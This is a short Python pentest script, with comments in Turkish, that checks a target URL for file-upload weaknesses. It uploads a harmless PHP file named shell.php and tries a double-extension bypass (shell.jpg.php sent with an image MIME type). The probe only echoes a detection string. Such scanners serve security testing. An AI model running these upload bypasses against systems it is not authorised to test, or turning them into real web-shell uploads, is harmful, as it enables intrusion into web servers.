import requests
from colorama import Fore

class UploadTester:
    def __init__(self, target_url):
        self.target_url = target_url

    def test_bypass_methods(self):
        print(f"\n{Fore.BLUE}[*] {self.target_url} için zafiyet testleri başlatıldı...{Fore.RESET}")
        
        # Test 1: Doğrudan PHP yükleme dene
        payload_normal = {'file': ('shell.php', '<?php echo "Zafiyet Tespit Edildi"; ?>', 'text/php')}
        
        # Test 2: Double Extension (Çift Uzantı) Bypass Testi (.jpg.php)
        payload_double = {'file': ('shell.jpg.php', '<?php echo "Zafiyet Tespit Edildi"; ?>', 'image/jpeg')}

        tests = {
            "Doğrudan PHP Yükleme": payload_normal,
            "Çift Uzantı (.jpg.php)": payload_double
        }

        for test_name, files in tests.items():
            try:
                response = requests.post(self.target_url, files=files, timeout=5)
                
                # Başarı kriteri: Sunucu 200/201 döndü mü veya yanıt içinde olumlu bir ifade var mı?
                if response.status_code in [200, 201] and any(x in response.text.lower() for x in ["success", "uploaded", "yüklendi"]):
                    print(f"{Fore.RED}[!!!] KRİTİK: {test_name} yöntemi başarılı oldu!{Fore.RESET}")
                else:
                    print(f"{Fore.YELLOW}[-] {test_name}: Başarısız (Sunucu reddetti).{Fore.RESET}")
            except requests.RequestException as e:
                print(f"{Fore.RED}[-] Bağlantı Hatası ({test_name}): {e}{Fore.RESET}")
